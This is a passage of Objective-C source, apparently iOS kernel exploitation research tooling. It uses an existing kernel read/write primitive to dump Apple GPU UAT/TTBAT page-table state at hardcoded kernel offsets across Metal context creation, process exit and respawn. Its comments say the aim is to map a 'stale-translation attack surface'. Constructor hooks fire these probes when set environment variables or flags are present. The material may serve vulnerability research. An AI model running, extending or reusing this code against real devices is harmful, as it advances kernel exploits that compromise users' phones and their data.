             r*32, w[r*8], w[r*8+1], w[r*8+2], w[r*8+3]);
    // follow slot-array pointer at H+0x78 and ctx ptr at H+0x138
    uint64_t slots = w[0x78/8];
    if (slots > 0xffff000000000000ULL) {
        uint64_t s[8]; memset(s,0,sizeof s);
        for (int i=0;i<8;++i) krw_kreadbuf(slots+(uint64_t)i*8,&s[i],8);
        PLog(@"  slots@%#llx: %016llx %016llx %016llx %016llx", slots, s[0],s[1],s[2],s[3]);
        PLog(@"              %016llx %016llx %016llx %016llx", s[4],s[5],s[6],s[7]);
    }
    uint64_t ctxp = w[0x138/8];
    if (ctxp > 0xffff000000000000ULL) {
        uint64_t c[4]; memset(c,0,sizeof c);
        for (int i=0;i<4;++i) krw_kreadbuf(ctxp+(uint64_t)i*8,&c[i],8);
        PLog(@"  ctx@%#llx: %016llx %016llx %016llx %016llx (ctx_id@+0x18=%#llx)",
             ctxp, c[0],c[1],c[2],c[3], c[3]);
    }
    UATWriteReport(@"ctx_race7.log");
}

static void CtxRace7Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race7") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE7") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE7 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race7.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx sess=%d", slide, H, sess);

            CR7DumpH(H, "STAGE0 idle (no GPU work yet)");

            // ---- real Metal work ----
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            if (!dev) { PLog(@"no MTLDevice"); exit(2); }
            PLog(@"MTLDevice: %@", dev.name);
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void spin(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint acc=0; for(uint i=0;i<200000;++i){ acc += i*g; } o[g]=acc; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            if (!lib) { PLog(@"lib fail: %@", err); exit(2); }
            id<MTLComputePipelineState> pso =
              [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"spin"] error:&err];
            if (!pso) { PLog(@"pso fail: %@", err); exit(2); }
            id<MTLBuffer> buf = [dev newBufferWithLength:64*4 options:MTLResourceStorageModeShared];
            PLog(@"Metal objects created");
            CR7DumpH(H, "STAGE1 after device+queue+pso+buffer creation");

            // submit and KEEP IN FLIGHT (no waitUntilCompleted)
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
            [en setComputePipelineState:pso];
            [en setBuffer:buf offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding];
            [cb commit];
            PLog(@"committed (in flight, NOT waited)");
            CR7DumpH(H, "STAGE2 shader IN FLIGHT");

            for (int i=0;i<5;++i) { usleep(30000); CR7DumpH(H, "STAGE2b in-flight +30ms"); }

            [cb waitUntilCompleted];
            PLog(@"completed status=%lu", (unsigned long)cb.status);
            CR7DumpH(H, "STAGE3 after completion");

            // ---- teardown: release everything, watch for remove_ctx_id ----
            buf = nil; pso = nil; lib = nil; cb = nil; en = nil;
            PLog(@"buffers/pso/lib released");
            CR7DumpH(H, "STAGE4 after buffer/pso release");
            q = nil;
            PLog(@"queue released");
            CR7DumpH(H, "STAGE5 after queue release");
            dev = nil;
            PLog(@"device released");
            for (int i=0;i<6;++i) { usleep(50000); CR7DumpH(H, "STAGE6 post-device-release +50ms"); }

            PLog(@"CTX_RACE7 done");
            UATWriteReport(@"ctx_race7.log");
            exit(0);
        }
    });
}

__attribute__((constructor(109)))
static void CtxRace7Ctor(void){ CtxRace7Entry(); }


// ============================================================================
// CTX-RACE8: read the REAL UAT state object, not the handoff page
//   race7 proved H(0xb80ec50 handoff) is byte-identical through real GPU work:
//   enabled(+0x80)=0, slots(+0x78)=0 -> that page is NOT live UAT state.
//   Init disasm (0xb4231a0) shows:
//     four globs 0xb80ec38/40/48/50 = IOMemoryMap objects (ASC/L2/TTBAT/handoff)
//     real state obj ptr stored at IOUAT+0x560, static obj at 0x7efe718,
//     init magic 0x0000000102210002 written at obj+0x40.
//   Here: read 0x7efe718 directly + scan all four map objects' backing addresses.
//   Launch with env CTX_RACE8=1.
// ============================================================================
static void CR8Dump(uint64_t addr, const char *tag, int nwords){
    if (!addr) { PLog(@"%s: addr=0", tag); return; }
    uint64_t w[64]; memset(w,0,sizeof w);
    if (nwords>64) nwords=64;
    for (int i=0;i<nwords;++i) krw_kreadbuf(addr+(uint64_t)i*8,&w[i],8);
    PLog(@"--- %s @%#llx ---", tag, addr);
    for (int r=0;r*8<nwords;++r) {
        int b=r*8;
        PLog(@"  +%03x: %016llx %016llx %016llx %016llx", b*8,
             w[b], b+1<nwords?w[b+1]:0, b+2<nwords?w[b+2]:0, b+3<nwords?w[b+3]:0);
    }
    UATWriteReport(@"ctx_race8.log");
}

static void CtxRace8Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race8") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE8") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE8 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race8.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            PLog(@"KRW ready slide=%#llx sess=%d", slide, sess);

            // static UAT state object seen in init: adrp 0x7efe000 + 0x718
            uint64_t stateStatic = 0xfffffe0007efe718ULL + slide;
            CR8Dump(stateStatic, "UAT STATE static obj (init magic @+0x40 = 0x102210002)", 24);

            // four IOMemoryMap object pointers
            const char *names[4] = {"ASC carveout","TTBR1 shared L2","TTBAT","GPU handoff"};
            for (int i=0;i<4;++i) {
                uint64_t globVA = 0xfffffe000b80ec38ULL + (uint64_t)i*8 + slide;
                uint64_t mapObj = 0;
                krw_kreadbuf(globVA, &mapObj, 8);
                PLog(@"glob[%d] %s: obj=%#llx", i, names[i], mapObj);
                if (!mapObj) continue;
                // IOMemoryMap: scan first 0x60 for a kernel VA that looks like a page
                uint64_t f[12]; memset(f,0,sizeof f);
                for (int k=0;k<12;++k) krw_kreadbuf(mapObj+(uint64_t)k*8,&f[k],8);
                for (int k=0;k<12;++k)
                    if (f[k] > 0xffff000000000000ULL)
                        PLog(@"   obj+%02x = %#llx (kernel VA candidate)", k*8, f[k]);
                // dump the page each map points at (guess: field with page-aligned VA)
                for (int k=0;k<12;++k) {
                    uint64_t v=f[k];
                    if (v > 0xffff000000000000ULL && (v & 0xFFF)==0) {
                        uint64_t m[4]={0};
                        for (int q=0;q<4;++q) krw_kreadbuf(v+(uint64_t)q*8,&m[q],8);
                        PLog(@"   page@%#llx (from obj+%02x): %016llx %016llx %016llx %016llx",
                             v, k*8, m[0],m[1],m[2],m[3]);
                    }
                }
                UATWriteReport(@"ctx_race8.log");
            }

            // now do real GPU work and re-read the static state obj
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err=nil;
            NSString *src=@"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void spin(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint a=0; for(uint i=0;i<200000;++i){a+=i*g;} o[g]=a; }\n";
            id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"spin"] error:&err];
            id<MTLBuffer> buf=[dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
            id<MTLCommandBuffer> cb=[q commandBuffer];
            id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
            [en setComputePipelineState:pso];
            [en setBuffer:buf offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding]; [cb commit];
            PLog(@"GPU work committed (in flight)");
            CR8Dump(stateStatic, "UAT STATE during in-flight GPU work", 24);
            [cb waitUntilCompleted];
            CR8Dump(stateStatic, "UAT STATE after completion", 24);
            buf=nil;pso=nil;lib=nil;cb=nil;en=nil;q=nil;dev=nil;
            for (int i=0;i<4;++i){ usleep(50000);
                CR8Dump(stateStatic, "UAT STATE post-teardown", 24); }

            PLog(@"CTX_RACE8 done");
            UATWriteReport(@"ctx_race8.log");
            exit(0);
        }
    });
}

__attribute__((constructor(110)))
static void CtxRace8Ctor(void){ CtxRace8Entry(); }


// ============================================================================
// CTX-RACE9: watch the REAL TTBAT (glob[2] @0xb80ec48), not handoff (glob[3])
//   race8 revealed the four globs ARE page addresses (page-aligned, contiguous):
//     [0] ASC carveout 0x...3a8000  [1] TTBR1 L2 0x...428000
//     [2] TTBAT        0x...42c000  [3] handoff  0x...430000
//   ep10 SET / ep11 REMOVE write TTBAT[ctx*16] descriptor pairs.
//   We had been sampling handoff (one page off) the entire time.
//   Here: full 64-slot TTBAT dump before / in-flight / after / teardown.
//   Launch with env CTX_RACE9=1.
// ============================================================================
static uint64_t gCR9TTBAT = 0;
static uint64_t gCR9Base[128];
static void CR9Dump(const char *tag){
    if (!gCR9TTBAT) return;
    uint64_t w[128]; memset(w,0,sizeof w);
    for (int i=0;i<128;++i) krw_kreadbuf(gCR9TTBAT+(uint64_t)i*8,&w[i],8);
    int changed=0, nonzero=0;
    for (int i=0;i<128;++i){ if (w[i]!=gCR9Base[i]) changed++; if (w[i]) nonzero++; }
    PLog(@"TTBAT %s: nonzero=%d/128 changed=%d", tag, nonzero, changed);
    for (int ctx=0;ctx<16;++ctx) {
        uint64_t d0=w[ctx*2], d1=w[ctx*2+1];
        if (d0||d1) PLog(@"  ctx[%2d] d0=%016llx d1=%016llx valid0=%llu valid1=%llu",
                          ctx, d0, d1, d0&1, d1&1);
    }
    for (int i=0;i<128;++i) gCR9Base[i]=w[i];
    UATWriteReport(@"ctx_race9.log");
}

static void CtxRace9Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race9") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE9") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE9 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race9.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            krw_kreadbuf(0xfffffe000b80ec48ULL + slide, &gCR9TTBAT, 8);
            uint64_t handoff=0; krw_kreadbuf(0xfffffe000b80ec50ULL + slide, &handoff, 8);
            PLog(@"KRW ready slide=%#llx sess=%d TTBAT=%#llx handoff=%#llx",
                 slide, sess, gCR9TTBAT, handoff);
            if (!gCR9TTBAT) { PLog(@"TTBAT null"); exit(2); }

            memset(gCR9Base,0,sizeof gCR9Base);
            CR9Dump("STAGE0 idle");

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err=nil;
            NSString *src=@"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void spin(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint a=0; for(uint i=0;i<400000;++i){a+=i*g;} o[g]=a; }\n";
            id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"spin"] error:&err];
            id<MTLBuffer> buf=[dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
            CR9Dump("STAGE1 objects created");

            id<MTLCommandBuffer> cb=[q commandBuffer];
            id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
            [en setComputePipelineState:pso];
            [en setBuffer:buf offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding]; [cb commit];
            PLog(@"committed IN FLIGHT");
            CR9Dump("STAGE2 in-flight");
            for (int i=0;i<6;++i){ usleep(20000); CR9Dump("STAGE2b in-flight+20ms"); }
            [cb waitUntilCompleted];
            PLog(@"completed status=%lu",(unsigned long)cb.status);
            CR9Dump("STAGE3 completed");

            // second submission on same queue: does ctx get reused / new slot?
            id<MTLCommandBuffer> cb2=[q commandBuffer];
            id<MTLComputeCommandEncoder> en2=[cb2 computeCommandEncoder];
            [en2 setComputePipelineState:pso];
            [en2 setBuffer:buf offset:0 atIndex:0];
            [en2 dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en2 endEncoding]; [cb2 commit]; [cb2 waitUntilCompleted];
            CR9Dump("STAGE4 second submission");

            buf=nil;pso=nil;lib=nil;cb=nil;en=nil;cb2=nil;en2=nil;
            CR9Dump("STAGE5 buffers released");
            q=nil; CR9Dump("STAGE6 queue released");
            dev=nil;
            for (int i=0;i<6;++i){ usleep(40000); CR9Dump("STAGE7 device released+40ms"); }

            PLog(@"CTX_RACE9 done");
            UATWriteReport(@"ctx_race9.log");
            exit(0);
        }
    });
}

__attribute__((constructor(111)))
static void CtxRace9Ctor(void){ CtxRace9Entry(); }


// ============================================================================
// CTX-RACE10: catch ep11 REMOVE by task death, tight-sampling the real TTBAT
//   race9: ctx[8] valid 0->1 on shader commit (ep10 SET observed), but ARC
//   teardown of device/queue left it valid=1 for 240ms (no REMOVE).
//   slop27 01d2f755: ctx release only via explicit REMOVE ioctl; taskDied runs
//   0xBEE2 FREE_ALL_PAGE_TABLES; death-with-live-ctx asserts ctx_id==0xFFFF.
//   This run: child owns the ctx, parent tight-samples that slot across child
//   exit. Every transition is flushed to disk so a panic still leaves data.
//   Launch with env CTX_RACE10=1.
// ============================================================================
static void CtxRace10Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race10") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE10") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE10 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race10.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t TTBAT = 0;
            krw_kreadbuf(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            PLog(@"KRW ready slide=%#llx sess=%d TTBAT=%#llx", slide, sess, TTBAT);
            if (!TTBAT) { PLog(@"TTBAT null"); exit(2); }

            uint64_t base[128]; memset(base,0,sizeof base);
            for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&base[i],8);
            int baseValid=0; for (int c=0;c<64;++c) if (base[c*2]&1) baseValid++;
            PLog(@"baseline valid ctx slots=%d", baseValid);

            int toChild[2], toParent[2];
            if (pipe(toChild)||pipe(toParent)) { PLog(@"pipe fail"); exit(2); }
            pid_t kid = fork();
            if (kid == 0) {
                // ---- child: own a GPU context, then die ----
                close(toChild[1]); close(toParent[0]);
                @autoreleasepool {
                    id<MTLDevice> d = MTLCreateSystemDefaultDevice();
                    id<MTLCommandQueue> q = [d newCommandQueue];
                    NSError *e=nil;
                    NSString *s=@"#include <metal_stdlib>\nusing namespace metal;\n"
                      "kernel void k(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
                      "  uint a=0; for(uint i=0;i<300000;++i){a+=i*g;} o[g]=a; }\n";
                    id<MTLLibrary> l=[d newLibraryWithSource:s options:nil error:&e];
                    id<MTLComputePipelineState> p=[d newComputePipelineStateWithFunction:[l newFunctionWithName:@"k"] error:&e];
                    id<MTLBuffer> b=[d newBufferWithLength:256 options:MTLResourceStorageModeShared];
                    id<MTLCommandBuffer> cb=[q commandBuffer];
                    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
                    [en setComputePipelineState:p];
                    [en setBuffer:b offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    char r='R'; write(toParent[1],&r,1);
                    char g=0; read(toChild[0],&g,1);   // wait for parent's go
                    // die holding the context live (no ARC teardown of device)
                    _exit(0);
                }
                _exit(0);
            }
            // ---- parent ----
            close(toChild[0]); close(toParent[1]);
            char r=0; read(toParent[0],&r,1);
            PLog(@"child committed, scanning for new valid slot");
            uint64_t now[128]; memset(now,0,sizeof now);
            for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&now[i],8);
            int watch[16]; int nWatch=0;
            for (int c=0;c<64 && nWatch<16;++c) {
                if ((now[c*2]&1) && !(base[c*2]&1)) {
                    watch[nWatch++]=c;
                    PLog(@"NEW VALID ctx[%d] d0=%016llx d1=%016llx", c, now[c*2], now[c*2+1]);
                }
            }
            if (!nWatch) {
                // child reused an existing live slot -> watch ALL currently-valid slots
                PLog(@"no NEW slot; child reused existing ctx. Watching ALL valid slots:");
                for (int c=0;c<64 && nWatch<16;++c) {
                    if (now[c*2]&1) {
                        watch[nWatch++]=c;
                        PLog(@"  watch ctx[%d] d0=%016llx d1=%016llx", c, now[c*2], now[c*2+1]);
                    }
                }
            }
            UATWriteReport(@"ctx_race10.log");

            uint64_t prev[16]; for (int i=0;i<nWatch;++i) prev[i]=now[watch[i]*2];
            PLog(@"sending GO, child will _exit holding ctx");
            UATWriteReport(@"ctx_race10.log");
            char g='G'; write(toChild[1],&g,1);

            uint64_t t0=mach_absolute_time();
            mach_timebase_info_data_t tb; mach_timebase_info(&tb);
            int transitions=0;
            // tight sample for ~4 seconds
            while (1) {
                uint64_t el=(mach_absolute_time()-t0)*tb.numer/tb.denom/1000000;
                if (el>4000) break;
                for (int i=0;i<nWatch;++i) {
                    uint64_t d0=0,d1=0;
                    krw_kreadbuf(TTBAT+(uint64_t)watch[i]*16,&d0,8);
                    krw_kreadbuf(TTBAT+(uint64_t)watch[i]*16+8,&d1,8);
                    if (d0!=prev[i]) {
                        PLog(@"** t+%llums ctx[%d] d0 %016llx -> %016llx (valid %llu->%llu) d1=%016llx",
                             el, watch[i], prev[i], d0, prev[i]&1, d0&1, d1);
                        prev[i]=d0; transitions++;
                        UATWriteReport(@"ctx_race10.log");
                    }
                }
            }
            int ws=0; pid_t w=waitpid(kid,&ws,WNOHANG);
            PLog(@"transitions=%d child_wait=%d status=%#x", transitions, (int)w, ws);
            for (int i=0;i<nWatch;++i) {
                uint64_t d0=0,d1=0;
                krw_kreadbuf(TTBAT+(uint64_t)watch[i]*16,&d0,8);
                krw_kreadbuf(TTBAT+(uint64_t)watch[i]*16+8,&d1,8);
                PLog(@"final ctx[%d] d0=%016llx d1=%016llx valid=%llu", watch[i],d0,d1,d0&1);
            }
            PLog(@"CTX_RACE10 done");
            UATWriteReport(@"ctx_race10.log");
            exit(0);
        }
    });
}

__attribute__((constructor(112)))
static void CtxRace10Ctor(void){ CtxRace10Entry(); }


// ============================================================================
// CTX-RACE11: window measurement via posix_spawn generations
//   race9/10 established: ep10 SET on shader commit, ep11 REMOVE on process
//   exit (phys frame preserved, ctx field + valid cleared).
//   fork+Metal failed (Mach port inheritance) -> use posix_spawn instead.
//   Each generation: child owns a ctx, parent records (slot, phys d0, phys d1)
//   at SET, then tight-samples across child exit to time the REMOVE and check
//   whether a later generation REUSES the same physical frame.
//   Frame reuse across generations = the stale-translation attack surface.
//   Launch with env CTX_RACE11=1.
// ============================================================================
#import <spawn.h>
#import <mach-o/dyld.h>
extern char **environ;

static NSString* CR11MarkerPath(void){
    return [NSString stringWithFormat:@"%@/Documents/cr11_ready.txt", NSHomeDirectory()];
}

static void CtxRace11Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();

    // ---------- child role ----------
    if (getenv("CTX_RACE11_CHILD") != NULL) {
        @autoreleasepool {
            id<MTLDevice> d = MTLCreateSystemDefaultDevice();
            if (!d) { _exit(11); }
            id<MTLCommandQueue> q = [d newCommandQueue];
            NSError *e = nil;
            NSString *s = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint a=0; for(uint i=0;i<300000;++i){a+=i*g;} o[g]=a; }\n";
            id<MTLLibrary> l = [d newLibraryWithSource:s options:nil error:&e];
            if (!l) _exit(12);
            id<MTLComputePipelineState> p =
              [d newComputePipelineStateWithFunction:[l newFunctionWithName:@"k"] error:&e];
            if (!p) _exit(13);
            id<MTLBuffer> b = [d newBufferWithLength:4096 options:MTLResourceStorageModeShared];
            if (!b) _exit(14);
            // stamp magic so the frame content is identifiable
            uint32_t *w = (uint32_t*)b.contents;
            for (int i=0;i<1024;++i) w[i] = 0xC0FFEE00u | (uint32_t)(i & 0xff);
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
            [en setComputePipelineState:p];
            [en setBuffer:b offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            [@"ready" writeToFile:CR11MarkerPath() atomically:YES
                        encoding:NSUTF8StringEncoding error:nil];
            // hold the ctx live, then die without ARC teardown of the device
            usleep(400000);
            _exit(0);
        }
        _exit(0);
    }

    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race11") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE11") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE11 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race11.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t TTBAT = 0;
            krw_kreadbuf(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            PLog(@"KRW ready slide=%#llx sess=%d TTBAT=%#llx", slide, sess, TTBAT);
            if (!TTBAT) exit(2);

            char exe[4096]; uint32_t exesz = sizeof exe;
            if (_NSGetExecutablePath(exe, &exesz) != 0) { PLog(@"exe path fail"); exit(2); }
            PLog(@"child exe=%s", exe);

            mach_timebase_info_data_t tb; mach_timebase_info(&tb);
            uint64_t histPhys[32]; int nHist = 0;
            int reuseEvents = 0;

            for (int gen = 0; gen < 8; ++gen) {
                [[NSFileManager defaultManager] removeItemAtPath:CR11MarkerPath() error:nil];
                uint64_t before[128]; memset(before,0,sizeof before);
                for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&before[i],8);

                // build envp = environ + child flag
                int nenv=0; while (environ[nenv]) nenv++;
                char **envp = calloc((size_t)nenv+2, sizeof(char*));
                for (int i=0;i<nenv;++i) envp[i]=environ[i];
                envp[nenv] = (char*)"CTX_RACE11_CHILD=1";
                envp[nenv+1] = NULL;
                char *av[] = { exe, NULL };
                pid_t kid = 0;
                int rc = posix_spawn(&kid, exe, NULL, NULL, av, envp);
                free(envp);
                if (rc != 0) { PLog(@"gen%d spawn fail rc=%d", gen, rc); break; }
                PLog(@"gen%d spawned pid=%d", gen, kid);

                // wait for child ready marker (max 6s)
                uint64_t t0=mach_absolute_time(); BOOL ready=NO;
                while (1) {
                    uint64_t el=(mach_absolute_time()-t0)*tb.numer/tb.denom/1000000;
                    if (el>6000) break;
                    if ([[NSFileManager defaultManager] fileExistsAtPath:CR11MarkerPath()]) { ready=YES; break; }
                    usleep(2000);
                }
                if (!ready) { PLog(@"gen%d child never ready", gen); int ws; waitpid(kid,&ws,0); continue; }

                // find the newly-valid slot = ep10 SET
                uint64_t now[128]; memset(now,0,sizeof now);
                for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&now[i],8);
                int slot=-1;
                for (int c=0;c<64;++c)
                    if ((now[c*2]&1) && !(before[c*2]&1)) { slot=c; break; }
                if (slot<0) { PLog(@"gen%d no new valid slot", gen); int ws; waitpid(kid,&ws,0); continue; }
                uint64_t d0=now[slot*2], d1=now[slot*2+1];
                uint64_t phys0=d0 & 0x3FFFFFFC000ULL, phys1=d1 & 0x3FFFFFFC000ULL;
                PLog(@"gen%d SET ctx[%d] d0=%016llx d1=%016llx phys0=%#llx phys1=%#llx",
                     gen, slot, d0, d1, phys0, phys1);
                // frame reuse check
                for (int h=0;h<nHist;++h)
                    if (histPhys[h]==phys0 || histPhys[h]==phys1) {
                        reuseEvents++;
                        PLog(@"  ** FRAME REUSE gen%d phys %#llx seen before (hist idx %d)", gen, phys0, h);
                    }
                if (nHist<32) { histPhys[nHist++]=phys0; }
                if (nHist<32) { histPhys[nHist++]=phys1; }
                UATWriteReport(@"ctx_race11.log");

                // tight-sample across child death: time the REMOVE
                uint64_t tExitWatch=mach_absolute_time();
                uint64_t prev=d0; int removed=0; uint64_t removeMs=0;
                while (1) {
                    uint64_t el=(mach_absolute_time()-tExitWatch)*tb.numer/tb.denom/1000000;
                    if (el>3000) break;
                    uint64_t c0=0,c1=0;
                    krw_kreadbuf(TTBAT+(uint64_t)slot*16,&c0,8);
                    krw_kreadbuf(TTBAT+(uint64_t)slot*16+8,&c1,8);
                    if (c0!=prev) {
                        PLog(@"gen%d t+%llums ctx[%d] %016llx -> %016llx valid %llu->%llu d1=%016llx",
                             gen, el, slot, prev, c0, prev&1, c0&1, c1);
                        if (!(c0&1) && (prev&1)) { removed=1; removeMs=el;
                            PLog(@"  ** REMOVE observed gen%d at t+%llums phys preserved=%#llx",
                                 gen, el, c0 & 0x3FFFFFFC000ULL); }
                        prev=c0;
                        UATWriteReport(@"ctx_race11.log");
                    }
                    if (removed) break;
                }
                int ws=0; waitpid(kid,&ws,0);
                PLog(@"gen%d done removed=%d removeMs=%llu childStatus=%#x", gen, removed, removeMs, ws);
                UATWriteReport(@"ctx_race11.log");
            }
            PLog(@"CTX_RACE11 summary: generations=8 frameReuseEvents=%d", reuseEvents);
            PLog(@"CTX_RACE11 done");
            UATWriteReport(@"ctx_race11.log");
            exit(0);
        }
    });
}

__attribute__((constructor(113)))
static void CtxRace11Ctor(void){ CtxRace11Entry(); }
